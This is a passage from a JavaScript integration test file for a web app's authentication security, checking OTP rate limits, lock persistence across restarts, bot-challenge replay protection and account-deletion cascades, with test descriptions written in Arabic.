          record('2.32-lock-persist', 2,
            rsLock5Locked && rsLockCheck.status === 429 && rsLockCheck.json?.rateLimitExceeded === true,
            'استمرارية قفل 429 لمسارات كلمة المرور الحساسة بعد إعادة تشغيل الخادم الكاملة',
            `beforeRestartLocked=${rsLock5Locked}, status=${rsLockCheck.status}, rateLimit=${rsLockCheck.json?.rateLimitExceeded}`);
    
          // 2.34-grace-500ms: Session created <500ms before passwordChangedAt survives, >500ms rejected
          const grInRes = await req(rs2.base, 'GET', '/api/auth/me', undefined, { Cookie: rsGraceCookieIn });
          const grOutRes = await req(rs2.base, 'GET', '/api/auth/me', undefined, { Cookie: rsGraceCookieOut });
          record('2.34-grace-500ms', 2,
            grPatchedOk && grInRes.status === 200 && grOutRes.status === 401 && grOutRes.json?.sessionRevoked === true,
            'هامش السماح 500ms بعد passwordChangedAt (قبول جلسة ضمن 300ms ورفض جلسة أقدم بـ 1000ms)',
            `patched=${grPatchedOk}, within300ms=${grInRes.status}, older1000ms=${grOutRes.status}/${grOutRes.json?.sessionRevoked}`);
    
          // 1.40-resends-cap: Max 5 resends per pending registration
          const capResendRes = await req(rs2.base, 'POST', '/api/auth/register-resend-otp', { email: capResendEmail });
          record('1.40-resends-cap', 1,
            capResendRes.status === 429 && capResendRes.json?.rateLimitExceeded === true,
            'رفض إعادة إرسال رمز التسجيل بعد بلوغ السقف الأقصى (5 مرات)',
            `status=${capResendRes.status}`);
    
          // 1.39 / 6.11-limits: Progressive cooldowns (180s / 300s), HOURLY_LIMIT (5/1h), DAILY_LIMIT (8/24h)
          const r180 = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rl180Em }, { 'X-Forwarded-For': '198.51.100.161' });
          const r300 = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rl300Em }, { 'X-Forwarded-For': '198.51.100.162' });
          const rHour = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rlHourEm }, { 'X-Forwarded-For': '198.51.100.163' });
          const rDay = await req(rs2.base, 'POST', '/api/auth/send-reset-otp', { email: rlDayEm }, { 'X-Forwarded-For': '198.51.100.164' });
          record('1.39/6.11-limits', 1,
            r180.status === 429 && r180.json?.reason === 'COOLDOWN' && r180.json?.remainingSeconds > 60 && r180.json?.remainingSeconds <= 180 && Number(r180.res.headers.get('retry-after')) >= 60 &&
            r300.status === 429 && r300.json?.reason === 'COOLDOWN' && r300.json?.remainingSeconds > 180 && r300.json?.remainingSeconds <= 300 && Number(r300.res.headers.get('retry-after')) >= 180 &&
            rHour.status === 429 && rHour.json?.reason === 'HOURLY_LIMIT' && Number(rHour.res.headers.get('retry-after')) >= 1 &&
            rDay.status === 429 && rDay.json?.reason === 'DAILY_LIMIT' && Number(rDay.res.headers.get('retry-after')) >= 1,
            'التبريد التدريجي لـ OTP (180ث ثم 300ث) وسقف الساعة (5/ساعة) وسقف اليوم (8/24 ساعة) مع ترويسة Retry-After',
            `180=${r180.json?.reason}/${r180.json?.remainingSeconds}/ra=${r180.res.headers.get('retry-after')}, 300=${r300.json?.reason}/${r300.json?.remainingSeconds}/ra=${r300.res.headers.get('retry-after')}, hr=${rHour.json?.reason}/ra=${rHour.res.headers.get('retry-after')}, day=${rDay.json?.reason}/ra=${rDay.res.headers.get('retry-after')}`);
    
          // 7.30-cross-ip-lock: After OTP #1 exhausted (5 fails), 6th attempt against OTP #2 from rotating IP & Gmail alias stays 429 otpLocked
          const del730Res = await req(rs2.base, 'POST', '/api/auth/delete-account', {
            email: `del730${runId}+alias@googlemail.com`,
            password: 'Del730#Password1',
            otpCode: '777888'
          }, { 'X-Forwarded-For': '203.0.113.199' });
          record('7.30-cross-ip-lock', 7,
            del730Res.status === 429 && del730Res.json?.otpLocked === true,
            'استمرار قفل otpLocked بعد استنفاد OTP #1 حتى عند تجربة OTP #2 من IP بديل ومرادف Gmail',
            `status=${del730Res.status}, otpLocked=${del730Res.json?.otpLocked}`);
    
          // 5.6-time-reopen: Verify trusted 24h reopen, new-device 48h reopen, and auto-promotion to trusted after 48h
          const trRes = await req(rs2.base, 'POST', '/api/auth/change-password', { oldPassword: 'Tr1#StrongPassword', newPassword: 'Tr2#StrongPassword' }, { Cookie: rsTrU.cookie, 'x-device-id': 'tr_dev_1', 'User-Agent': 'TrustReUA/1.0', 'X-Forwarded-For': '198.51.100.171' });
          const ndRes1 = await req(rs2.base, 'POST', '/api/auth/change-password', { oldPassword: 'Nd1#StrongPassword', newPassword: 'Nd2#StrongPassword' }, { Cookie: rsNdCookie, 'x-device-id': 'new_dev', 'User-Agent': 'NewUA/1.0', 'X-Forwarded-For': '198.51.100.173' });
          const ndCookie2 = extractCookie(ndRes1.res, 'sc_session') || rsNdCookie;
          // Because knownDevices[ndFp] is >=48h old, new_dev is AUTO-PROMOTED to trusted (3/24h instead of 1/48h)!
          const ndRes2 = await req(rs2.base, 'POST', '/api/auth/change-password', { oldPassword: 'Nd2#StrongPassword', newPassword: 'Nd3#StrongPassword' }, { Cookie: ndCookie2, 'x-device-id': 'new_dev', 'User-Agent': 'NewUA/1.0', 'X-Forwarded-For': '198.51.100.173' });
          record('5.6-time-reopen', 5,
            trRes.status === 200 && ndRes1.status === 200 && ndRes2.status === 200,
            'إعادة فتح نافذة تغيير كلمة المرور بعد 24س (موثوق) و48س (جهاز جديد) وترقية الجهاز الجديد تلقائياً إلى موثوق',
            `trusted24h=${trRes.status}, newDev48h=${ndRes1.status}, autoPromoted2nd=${ndRes2.status}`);
    
          // 1.46 / 5.25 / 5.26: Pending reset OTP survives full restart and succeeds once!
          const rsResetDone = await req(rs2.base, 'POST', '/api/auth/reset-password-with-otp', {
            email: rsUser.user.email,
            otpCode: rsResetOtp,
            newPassword: 'Restart#Password2'
          });
          const rsLoginNew = await req(rs2.base, 'POST', '/api/auth/login', {
            identifier: rsUser.user.username,
            password: 'Restart#Password2'
          });
          record('1.46/5.25/5.26', 5,
            rsResetOtp.length === 6 && rsResetDone.status === 200 && rsLoginNew.status === 200,
            'استمرارية رمز إعادة تعيين كلمة المرور (OTP) المعلّق عبر إعادة تشغيل الخادم فعلياً (استرداد من القرص المحلي)',
            `otpLen=${rsResetOtp.length}, reset=${rsResetDone.status}, loginNew=${rsLoginNew.status}`);
    
          // 8.13 & 1.57-caps: Idle entry (>30m) cleaned & authThrottleStore + handshake/botChallenge/botToken stores pruned below 5000
          await new Promise(r => setTimeout(r, 200));
          const stateAfter = JSON.parse(fs.readFileSync(statePath, 'utf8'));
          const throttlesAfter = stateAfter.throttles || {};
          const throttleCount = Object.keys(throttlesAfter).length;
          const hsCount = Object.keys(stateAfter.handshakes || {}).length;
          const chCount = Object.keys(stateAfter.botChallenges || {}).length;
          const btCount = Object.keys(stateAfter.botTokens || {}).length;
          record('8.13', 8,
            !('idle_old_entry_813' in throttlesAfter) && throttleCount >= 4000 && throttleCount <= 4501,
            'التنظيف التلقائي لسجلات التقييد الخاملة (>30 دقيقة) وتقليم الذاكرة عند تجاوز 5,000 سجل',
            `idleRemoved=${!('idle_old_entry_813' in throttlesAfter)}, throttleCount=${throttleCount}`);
          record('1.57-caps', 1,
            hsCount >= 4000 && hsCount <= 4501 && chCount >= 4000 && chCount <= 4501 && btCount >= 4000 && btCount <= 4501,
            'تقليم مخازن handshakes وbotChallenges وbotTokens تلقائياً عند تجاوز 5,000 سجل',
            `hs=${hsCount}, ch=${chCount}, bt=${btCount}`);
    
          // 6.5 / 6.12: Handshake quota, botChallenge, and botToken survive full server restart and remain single-use
          const rsHsAfter = await req(rs2.base, 'GET', `/api/auth/check-availability?username=rscheck2_${runId}`, undefined, {
            'x-handshake-token': rsHsToken,
            'X-Forwarded-For': '198.51.100.250',
            'User-Agent': 'RestartBotUA/1.0'
          });
          await new Promise(r => setTimeout(r, 700));
          const rsChVerify1 = await req(rs2.base, 'POST', '/api/auth/verify-bot-challenge', {
            challengeId: rsChId,
            answer: String(rsChAnswer),
            elapsedMs: 900,
            telemetry: { elapsedMs: 900, keystrokes: 2 }
          }, { 'X-Forwarded-For': '198.51.100.250', 'User-Agent': 'RestartBotUA/1.0' });
          const rsChReplay = await req(rs2.base, 'POST', '/api/auth/verify-bot-challenge', {
            challengeId: rsChId,
            answer: String(rsChAnswer),
            elapsedMs: 900,
            telemetry: { elapsedMs: 900, keystrokes: 2 }
          }, { 'X-Forwarded-For': '198.51.100.250', 'User-Agent': 'RestartBotUA/1.0' });
          const rsSeedBtUse1 = await req(rs2.base, 'POST', '/api/security/verify-captcha', { botToken: rsSeedBotToken }, {
            'X-Forwarded-For': '198.51.100.251',
            'User-Agent': 'RestartBotUA/1.0'
          });
          const rsSeedBtReplay = await req(rs2.base, 'POST', '/api/security/verify-captcha', { botToken: rsSeedBotToken }, {
            'X-Forwarded-For': '198.51.100.251',
            'User-Agent': 'RestartBotUA/1.0'
          });
          const stateAfterBot = JSON.parse(fs.readFileSync(statePath, 'utf8'));
          const hsUsedAfter = stateAfterBot.handshakes?.[rsHsToken]?.usedChecks;
          const rsChIssuedToken = String(rsChVerify1.json?.botToken || '').startsWith('sc_bt_');
          record('6.5/6.12', 6,
            rsHsUsedBefore === 1 && rsHsAfter.status === 200 && hsUsedAfter === 2 &&
            rsChVerify1.status === 200 && rsChIssuedToken && rsChReplay.status === 403 && rsChReplay.json?.isBot === true &&
            rsSeedBtUse1.status === 200 && rsSeedBtReplay.status === 403 && rsSeedBtReplay.json?.isBot === true && rsSeedBtReplay.json?.invalidBotToken === true,
            'استمرارية تصريح Handshake وتحدي البوت ورمز botToken على القرص عبر إعادة التشغيل مع منع إعادة الاستخدام',
            `hsUsed=${rsHsUsedBefore}->${hsUsedAfter}, ch=${rsChVerify1.status}/bt=${rsChIssuedToken}/${rsChReplay.status}/${rsChReplay.json?.isBot}, bt=${rsSeedBtUse1.status}/${rsSeedBtReplay.status}/${rsSeedBtReplay.json?.invalidBotToken}`);
    
          // 7.18: Delete preflight flags & emailMissing rejection when account has no email
          const pre718 = await req(rs2.base, 'POST', '/api/auth/delete-account/preflight', { userId: noEmailId });
          const reqOtp718 = await req(rs2.base, 'POST', '/api/auth/delete-account/request-otp', { userId: noEmailId });
          record('7.18', 7,
            pre718.status === 200 && pre718.json?.canDelete === true && pre718.json?.hasEmail === false &&
            pre718.json?.hasVerifiedEmail === false && pre718.json?.requiresEmailOtp === false &&
            reqOtp718.status === 400 && reqOtp718.json?.emailMissing === true,
            'أعلام فحص ما قبل الحذف (preflight) ورفض request-otp عند غياب البريد الإلكتروني',
            `pre=${pre718.status}/hasEmail=${pre718.json?.hasEmail}, reqOtp=${reqOtp718.status}/${reqOtp718.json?.emailMissing}`);
        } finally {
          await rs2.stop();
        }
    
        // 5.5-cycle-p4-p1: Dedicated quick restart test proving P1 exits last-3 history after P1->P2->P3->P4->P5 and becomes reusable again
        const cy1 = startServerInstance({ port: 3195, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
        await waitForHealth(cy1.base);
        const cyU = await registerApiUser(cy1.base, { displayName: 'Cycle4', username: `cy4_${runId}`, email: `cy4_${runId}@gmail.com`, password: 'CycP1#StrongPass' });
        const cy1Chg = await req(cy1.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP1#StrongPass', newPassword: 'CycP2#StrongPass' }, { Cookie: cyU.cookie });
        const cyC2 = extractCookie(cy1Chg.res, 'sc_session') || cyU.cookie;
        const cy2Chg = await req(cy1.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP2#StrongPass', newPassword: 'CycP3#StrongPass' }, { Cookie: cyC2 });
        const cyC3 = extractCookie(cy2Chg.res, 'sc_session') || cyC2;
        const cy3Chg = await req(cy1.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP3#StrongPass', newPassword: 'CycP4#StrongPass' }, { Cookie: cyC3 });
        const cyC4 = extractCookie(cy3Chg.res, 'sc_session') || cyC3;
        await sleep(200);
        await cy1.stop();
    
        const cyUsers = JSON.parse(fs.readFileSync(usersPath, 'utf8'));
        const cyIdx = cyUsers.findIndex(u => u && u.id === cyU.user.id);
        if (cyIdx >= 0) cyUsers[cyIdx].passwordChangeEvents = [];
        fs.writeFileSync(usersPath, JSON.stringify(cyUsers, null, 2), 'utf8');
    
        const cy2 = startServerInstance({ port: 3196, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
        try {
          await waitForHealth(cy2.base);
          const p1StillBlocked = await req(cy2.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP4#StrongPass', newPassword: 'CycP1#StrongPass' }, { Cookie: cyC4 });
          const cy4Chg = await req(cy2.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP4#StrongPass', newPassword: 'CycP5#StrongPass' }, { Cookie: cyC4 });
          const cyC5 = extractCookie(cy4Chg.res, 'sc_session') || cyC4;
          const p2BlockedAfterP5 = await req(cy2.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP5#StrongPass', newPassword: 'CycP2#StrongPass' }, { Cookie: cyC5 });
          const p1AllowedAfterP5 = await req(cy2.base, 'POST', '/api/auth/change-password', { oldPassword: 'CycP5#StrongPass', newPassword: 'CycP1#StrongPass' }, { Cookie: cyC5 });
          record('5.5-cycle-p4-p1', 5,
            p1StillBlocked.status === 400 && p1StillBlocked.json?.passwordReused === true &&
            cy4Chg.status === 200 && p2BlockedAfterP5.status === 400 && p2BlockedAfterP5.json?.passwordReused === true &&
            p1AllowedAfterP5.status === 200,
            'خروج P1 من تاريخ آخر 3 كلمات سر بعد دورة كاملة (P1→P2→P3→P4→P5) وإتاحة إعادة استخدامها مع بقاء P2 محجوبة',
            `p1AtP4=${p1StillBlocked.status}, p4to5=${cy4Chg.status}, p2AtP5=${p2BlockedAfterP5.status}, p1AtP5=${p1AllowedAfterP5.status}`);
        } finally {
          await cy2.stop();
        }
    
        // 1.36 / 7.7-otp-expired: Verify each remaining flow independently (since expiry triggers synchronous persistSecurityState pruning)
        const expFlowResults = { reg: exReg };
        const expCases = [
          ['ver', 'pendingVerifyOtps', rsExpVerU.user.id, { code: '333444', userId: rsExpVerU.user.id, email: rsExpVerU.user.email, canonicalEmail: rsExpVerU.user.email, createdAt: Date.now() - 900000, expiresAt: Date.now() - 1000, attempts: 0 }, '/api/auth/email/confirm-verify-otp', { otpCode: '333444' }, { Cookie: rsExpVerU.cookie }],
          ['chg', 'pendingEmailChanges', rsExpVerU.user.id, { code: '444555', userId: rsExpVerU.user.id, email: rsExpVerU.user.email, pendingNewEmail: `expchg_new_${runId}@gmail.com`, canonicalEmail: `expchg_new_${runId}@gmail.com`, createdAt: Date.now() - 900000, expiresAt: Date.now() - 1000, attempts: 0 }, '/api/auth/change-email/confirm', { newEmail: `expchg_new_${runId}@gmail.com`, otpCode: '444555' }, { Cookie: rsExpVerU.cookie }],
          ['rst', 'pendingResetOtps', rsExpVerU.user.email, { code: '555666', userId: rsExpVerU.user.id, email: rsExpVerU.user.email, canonicalEmail: rsExpVerU.user.email, createdAt: Date.now() - 900000, expiresAt: Date.now() - 1000, attempts: 0 }, '/api/auth/reset-password-with-otp', { email: rsExpVerU.user.email, otpCode: '555666', newPassword: 'ExpNew#Password1' }, {}],
          ['del', 'pendingDeleteOtps', `del_uid:${rsExpVerU.user.id}`, { code: '666777', userId: rsExpVerU.user.id, email: rsExpVerU.user.email, canonicalEmail: rsExpVerU.user.email, createdAt: Date.now() - 900000, expiresAt: Date.now() - 1000, attempts: 0 }, '/api/auth/delete-account', { userId: rsExpVerU.user.id, password: 'ExpVer#Password1', otpCode: '666777' }, {}]
        ];
        for (let i = 0; i < expCases.length; i++) {
          const [label, mapName, key, recVal, ep, body, hdrs] = expCases[i];
          const st = JSON.parse(fs.readFileSync(statePath, 'utf8'));
          st[mapName] = st[mapName] || {};
          st[mapName][key] = recVal;
          fs.writeFileSync(statePath, JSON.stringify(st, null, 2), 'utf8');
          const es = startServerInstance({ port: 3201 + i, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
          try {
            await waitForHealth(es.base);
            expFlowResults[label] = await req(es.base, 'POST', ep, body, hdrs);
          } finally {
            await es.stop();
          }
        }
        const allExpOk = Object.values(expFlowResults).every(r => r.status === 400 && r.json?.otpExpired === true);
        record('1.36/7.7-otp-expired', 1, allExpOk,
          'رفض رمز OTP منتهي الصلاحية (otpExpired: true) في جميع المسارات الخمسة',
          Object.entries(expFlowResults).map(([k, r]) => `${k}=${r.status}/${r.json?.otpExpired}${r.json?.otpExpired ? '' : `(${JSON.stringify(r.json)})`}`).join(', '));
    
        // 6.8-bot-expired: Isolated server instance so persistSecurityState does NOT pre-prune the challenge before verify-bot-challenge checks (now > ch.expiresAt)
        const expChIdIso = `ch_exp_iso_${runId}`;
        const stExpBot = JSON.parse(fs.readFileSync(statePath, 'utf8'));
        stExpBot.botChallenges = stExpBot.botChallenges || {};
        stExpBot.botChallenges[expChIdIso] = {
          id: expChIdIso,
          answer: 42,
          ip: '198.51.100.252',
          userAgent: 'ExpBotUA/1.0',
          createdAt: Date.now() - 1000,
          expiresAt: Date.now() + 1800
        };
        fs.writeFileSync(statePath, JSON.stringify(stExpBot, null, 2), 'utf8');
        const esBot = startServerInstance({ port: 3205, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
        try {
          await waitForHealth(esBot.base);
          const expChLoadedOnDisk = Boolean(JSON.parse(fs.readFileSync(statePath, 'utf8')).botChallenges?.[expChIdIso]);
          await sleep(2000);
          const expChRes = await req(esBot.base, 'POST', '/api/auth/verify-bot-challenge', {
            challengeId: expChIdIso,
            answer: '42',
            elapsedMs: 900,
            telemetry: { elapsedMs: 900, keystrokes: 2 }
          }, { 'X-Forwarded-For': '198.51.100.252', 'User-Agent': 'ExpBotUA/1.0' });
          record('6.8-bot-expired', 6,
            expChLoadedOnDisk && expChRes.status === 403 && expChRes.json?.isBot === true && String(expChRes.json?.message || '').includes('منتهي الصلاحية'),
            'رفض تحدي التحقق البشري داخل verify-bot-challenge بعد انتهاء صلاحيته فعلياً (now > expiresAt)',
            `loadedBefore=${expChLoadedOnDisk}, status=${expChRes.status}, isBot=${expChRes.json?.isBot}, msg="${expChRes.json?.message || ''}"`);
        } finally {
          await esBot.stop();
        }
    
        // 7.cascade-del-anti-relink: Complete deletion cascade, cross-party preservation («الحساب محذوف»),
        // frozen conversation lock (403), secondary keyring deletion, and same username/email re-registration isolation
        const esCas = startServerInstance({ port: 3206, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
        try {
          await waitForHealth(esCas.base);
          const casUname = `cas_a_${runId}`;
          const casEmail = `cas_a_${runId}@gmail.com`;
          const casA = await registerApiUser(esCas.base, { displayName: 'CasUserA', username: casUname, email: casEmail, password: 'CasA#StrongPass1' });
          const casB = await registerApiUser(esCas.base, { displayName: 'CasUserB', username: `cas_b_${runId}`, email: `cas_b_${runId}@gmail.com`, password: 'CasB#StrongPass1' });
          const casC = await registerApiUser(esCas.base, { displayName: 'CasUserC', username: `cas_c_${runId}`, email: `cas_c_${runId}@gmail.com`, password: 'CasC#StrongPass1' });
    
          // Seed A's post, B's post (+ A's comment & like on B's post), A's product, B's product (+ A's review on B's product),
          // B's cart containing A's product, two orders (B buys from A, A buys from B), and A<->B conversation
          const aPostId = `post_${crypto.randomUUID()}`;
          const bPostId = `post_${crypto.randomUUID()}`;
          const aCommentId = `c_${crypto.randomUUID()}`;
          const aProdId = `prod_${crypto.randomUUID()}`;
          const bProdId = `prod_${crypto.randomUUID()}`;
          const aRevId = `rev_${crypto.randomUUID()}`;
          const orderBFromA = `ord_${crypto.randomUUID()}`;
          const orderAFromB = `ord_${crypto.randomUUID()}`;
          const convAB = `conv_${crypto.randomUUID()}`;
          const nowIso = new Date().toISOString();
    
          await req(esCas.base, 'POST', '/api/posts', {
            id: aPostId, title: 'Post A', description: 'Owned by A', createdAt: nowIso
          }, { Cookie: casA.cookie });
          await req(esCas.base, 'POST', '/api/posts', {
            id: bPostId, title: 'Post B', description: 'Owned by B', createdAt: nowIso
          }, { Cookie: casB.cookie });
          await req(esCas.base, 'POST', `/api/posts/${encodeURIComponent(bPostId)}/comments`, {
            comment: { id: aCommentId, text: 'Comment from A' }
          }, { Cookie: casA.cookie });
          await req(esCas.base, 'POST', `/api/posts/${encodeURIComponent(bPostId)}/like`, { desiredLiked: true }, { Cookie: casA.cookie });
          await req(esCas.base, 'POST', `/api/posts/${encodeURIComponent(bPostId)}/like`, { desiredLiked: true }, { Cookie: casB.cookie });
    
          await req(esCas.base, 'POST', '/api/products', {
            id: aProdId, title: 'Product A', price: 15
          }, { Cookie: casA.cookie });
          await req(esCas.base, 'POST', '/api/products', {
            id: bProdId, title: 'Product B', price: 25
          }, { Cookie: casB.cookie });
          await req(esCas.base, 'POST', '/api/cart', {
            items: [
              { product: { id: aProdId, sellerId: casA.user.id, title: 'Product A', price: 15 }, quantity: 1 },
              { product: { id: bProdId, sellerId: casB.user.id, title: 'Product B', price: 25 }, quantity: 1 }
            ]
          }, { Cookie: casB.cookie });
          await req(esCas.base, 'POST', '/api/orders', [
            { id: orderBFromA, productId: aProdId, quantity: 1 }
          ], { Cookie: casB.cookie });
          await req(esCas.base, 'POST', '/api/orders', [
            { id: orderAFromB, productId: bProdId, quantity: 1 }
          ], { Cookie: casA.cookie });
          await req(esCas.base, 'POST', '/api/products', {
            id: bProdId,
            reviews: [{ id: aRevId, buyerId: casA.user.id, rating: 5, comment: 'Nice B' }]
          }, { Cookie: casA.cookie });
          await req(esCas.base, 'POST', '/api/conversations', {
            id: convAB, type: 'social',
            participantId: casB.user.id,
            messages: [{ id: `msg_${crypto.randomUUID()}`, text: 'Hello B' }]
          }, { Cookie: casA.cookie });
    
          // Seed a pending verify OTP and pending reset OTP for A (keyed by canonEmail AND userId) to verify full cleanup
          const preDelState = JSON.parse(fs.readFileSync(statePath, 'utf8'));
          preDelState.pendingVerifyOtps = preDelState.pendingVerifyOtps || {};
          preDelState.pendingVerifyOtps[casEmail] = { code: '111222', userId: casA.user.id, email: casEmail, canonicalEmail: casEmail, createdAt: Date.now(), expiresAt: Date.now() + 600000, attempts: 0 };
          preDelState.pendingResetOtps = preDelState.pendingResetOtps || {};
          preDelState.pendingResetOtps[casEmail] = { code: '333444', userId: casA.user.id, email: casEmail, canonicalEmail: casEmail, createdAt: Date.now(), expiresAt: Date.now() + 600000, attempts: 0 };
          fs.writeFileSync(statePath, JSON.stringify(preDelState, null, 2), 'utf8');
    
          // Restart esCas so in-memory OTP maps load the seeded entries
          await esCas.stop();
          const esCas2 = startServerInstance({ port: 3206, env: { NODE_ENV: 'development', TRUST_PROXY: 'true', LIVE_TEST_BOT_SECRET: TEST_SECRET } });
          await waitForHealth(esCas2.base);
    
          // Delete A via secondary keyring cookie (active session is C!)
          const casDelRes = await req(esCas2.base, 'POST', '/api/auth/delete-account', {
            userId: casA.user.id, password: 'CasA#StrongPass1'
          }, { Cookie: casC.cookie });
    
          // Verify C's session is still active after deleting non-active A
          const cStillAlive = await req(esCas2.base, 'GET', '/api/auth/me', undefined, { Cookie: casC.cookie });
    
          // Verify pending verify & reset OTP maps keyed by canonEmail were wiped on deletion
          const postDelState = JSON.parse(fs.readFileSync(statePath, 'utf8'));
          const otpMapsCleared = !postDelState.pendingVerifyOtps?.[casEmail] && !postDelState.pendingResetOtps?.[casEmail];
    
          // Verify cascade on posts, comments, likes, products, reviews, rating, and B's cart
          const postsAfter = await req(esCas2.base, 'GET', '/api/posts');
          const aPostGone = !(postsAfter.json || []).some(p => p.id === aPostId);
          const bPostAfter = (postsAfter.json || []).find(p => p.id === bPostId);
          const aCommentGone = Boolean(bPostAfter && !(bPostAfter.comments || []).some(c => c.id === aCommentId));
          const aLikeGoneFromPost = Boolean(bPostAfter && !(bPostAfter.likedUserIds || []).includes(casA.user.id) && bPostAfter.likedUserIds?.includes(casB.user.id));
    
          const prodsAfter = await req(esCas2.base, 'GET', '/api/products');
          const aProdGone = !(prodsAfter.json || []).some(p => p.id === aProdId);
          const bProdAfter = (prodsAfter.json || []).find(p => p.id === bProdId);
          const aRevGone = Boolean(bProdAfter && !(bProdAfter.reviews || []).some(r => r.id === aRevId) && bProdAfter.rating === 0 && bProdAfter.seller?.rating === 0);
          const aLikeGoneFromProd = Boolean(bProdAfter && !(bProdAfter.likedUserIds || []).includes(casA.user.id) && !(bProdAfter.likedUserIds || []).includes(casB.user.id));
    
          const bCartAfter = await req(esCas2.base, 'GET', '/api/cart', undefined, { Cookie: casB.cookie });
          const aProdRemovedFromBCart = Array.isArray(bCartAfter.json) && !bCartAfter.json.some(i => i?.product?.id === aProdId) && bCartAfter.json.some(i => i?.product?.id === bProdId);
    
          // Verify B's orders (both as buyer and as seller) preserved & marked «الحساب محذوف»
          const bBuyerOrders = await req(esCas2.base, 'GET', '/api/orders', undefined, { Cookie: casB.cookie });
          const bSellerOrders = await req(esCas2.base, 'GET', '/api/orders?sellerId=me', undefined, { Cookie: casB.cookie });
          const ordBA = (bBuyerOrders.json || []).find(o => o.id === orderBFromA);
          const ordAB = (bSellerOrders.json || []).find(o => o.id === orderAFromB);
          const ordPreserved = Boolean(
            ordBA && ordBA.sellerDeleted === true && String(ordBA.sellerDisplayName || '').includes('الحساب محذوف') &&
            ordAB && ordAB.buyerDeleted === true && String(ordAB.buyerDisplayName || '').includes('الحساب محذوف')
          );
    
          // Verify B's conversation preserved & marked «الحساب محذوف», and sending new message returns 403
          const bConvsAfter = await req(esCas2.base, 'GET', '/api/conversations', undefined, { Cookie: casB.cookie });
          const oldConvForB = (bConvsAfter.json || []).find(c => c.id === convAB);
          const convPreservedAndMarked = Boolean(
            oldConvForB && oldConvForB.creatorDeleted === true &&
            String(oldConvForB.creatorDisplayName || '').includes('الحساب محذوف') &&
            Array.isArray(oldConvForB.deletedParticipantIds) && oldConvForB.deletedParticipantIds.includes(casA.user.id)
          );
          const sendBlocked = await req(esCas2.base, 'POST', `/api/conversations/${encodeURIComponent(convAB)}/messages`, {
            message: { id: `msg_${crypto.randomUUID()}`, text: 'Try after delete' }
          }, { Cookie: casB.cookie });
    
          // Verify product seller CAN delete a review on their own product while unrelated A2 gets 403
          const cOrdId = `ord_${crypto.randomUUID()}`;
          const cRevId = `rev_${crypto.randomUUID()}`;
          await req(esCas2.base, 'POST', '/api/orders', [{ id: cOrdId, productId: bProdId, quantity: 1 }], { Cookie: casC.cookie });
          await req(esCas2.base, 'POST', '/api/products', {
            id: bProdId,
            reviews: [{ id: cRevId, buyerId: casC.user.id, rating: 4, comment: 'From C' }]
          }, { Cookie: casC.cookie });
    
          // Re-register A2 with the EXACT SAME username and email (new userId!)
          const casA2 = await registerApiUser(esCas2.base, { displayName: 'CasUserA2', username: casUname, email: casEmail, password: 'CasA2#StrongPass1' });
          const newUidDifferent = casA2.user.id !== casA.user.id;
          const a2BuyerOrders = await req(esCas2.base, 'GET', '/api/orders', undefined, { Cookie: casA2.cookie });
          const a2SellerOrders = await req(esCas2.base, 'GET', '/api/orders?sellerId=me', undefined, { Cookie: casA2.cookie });
          const a2Convs = await req(esCas2.base, 'GET', '/api/conversations', undefined, { Cookie: casA2.cookie });
          const a2LegacyConvs = await req(esCas2.base, 'GET', `/api/conversations?username=${encodeURIComponent(casUname)}`, undefined, { Cookie: casA2.cookie });
    
          // A2 must NOT be able to delete B's post/product/review using requesterUserId, while seller B CAN delete review on B's product
          const a2DelBPost = await req(esCas2.base, 'DELETE', `/api/posts/${encodeURIComponent(bPostId)}?requesterUserId=${encodeURIComponent(casA2.user.id)}`, undefined, { Cookie: casA2.cookie });
          const a2DelBProd = await req(esCas2.base, 'DELETE', `/api/products/${encodeURIComponent(bProdId)}?requesterUserId=${encodeURIComponent(casA2.user.id)}`, undefined, { Cookie: casA2.cookie });
          const a2DelCRev = await req(esCas2.base, 'DELETE', `/api/products/${encodeURIComponent(bProdId)}/reviews/${encodeURIComponent(cRevId)}?requesterUserId=${encodeURIComponent(casA2.user.id)}`, undefined, { Cookie: casA2.cookie });
          const bSellerDelCRev = await req(esCas2.base, 'DELETE', `/api/products/${encodeURIComponent(bProdId)}/reviews/${encodeURIComponent(cRevId)}`, undefined, { Cookie: casB.cookie });
    
          // Starting a new conversation between B and A2 creates a brand-new ID and keeps old conv marked deleted
          const newConvId = `conv_${crypto.randomUUID()}`;
          const newConvRes = await req(esCas2.base, 'POST', '/api/conversations', {
            id: newConvId, type: 'social',
            participantId: casA2.user.id,
            messages: [{ id: `msg_${crypto.randomUUID()}`, text: 'Fresh chat' }]
          }, { Cookie: casB.cookie });
          const bConvsFinal = await req(esCas2.base, 'GET', '/api/conversations', undefined, { Cookie: casB.cookie });
          const oldConvStillDeleted = (bConvsFinal.json || []).find(c => c.id === convAB)?.creatorDeleted === true;
          const newConvSeparate = Boolean(newConvRes.status === 200 && newConvRes.json?.id === newConvId && newConvId !== convAB);
    
          record('7.cascade-del-anti-relink', 7,
            casDelRes.status === 200 &&
            cStillAlive.status === 200 && cStillAlive.json?.user?.id === casC.user.id &&
            otpMapsCleared &&
            aPostGone && aCommentGone && aLikeGoneFromPost &&
            aProdGone && aRevGone && aLikeGoneFromProd &&
            aProdRemovedFromBCart &&
            ordPreserved &&
            convPreservedAndMarked && sendBlocked.status === 403 && sendBlocked.json?.error === 'CONVERSATION_PARTICIPANT_DELETED' &&
            newUidDifferent &&
            (a2BuyerOrders.json || []).length === 0 && (a2SellerOrders.json || []).length === 0 &&
            (a2Convs.json || []).length === 0 && !(a2LegacyConvs.json || []).some(c => c.id === convAB) &&
